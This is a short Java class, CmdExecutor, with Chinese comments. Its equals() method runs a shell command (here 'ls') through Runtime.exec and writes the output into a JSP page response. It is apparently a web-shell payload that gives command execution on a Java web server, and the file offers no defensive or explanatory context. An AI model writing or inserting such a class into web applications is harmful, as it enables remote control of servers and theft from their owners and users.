import java.io.*;

public class CmdExecutor {
    public boolean equals(Object obj) {
        try {
            // 执行命令并返回结果
            String cmd = "ls";
            Process process = Runtime.getRuntime().exec(cmd);
            
            BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()));
            
            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
            
            // 将结果写入响应
            if (obj instanceof javax.servlet.jsp.PageContext) {
                javax.servlet.jsp.PageContext pageContext = (javax.servlet.jsp.PageContext) obj;
                pageContext.getResponse().getWriter().write(output.toString());
            }
            
            return true;
        } catch (Exception e) {
            return false;
        }
    }
}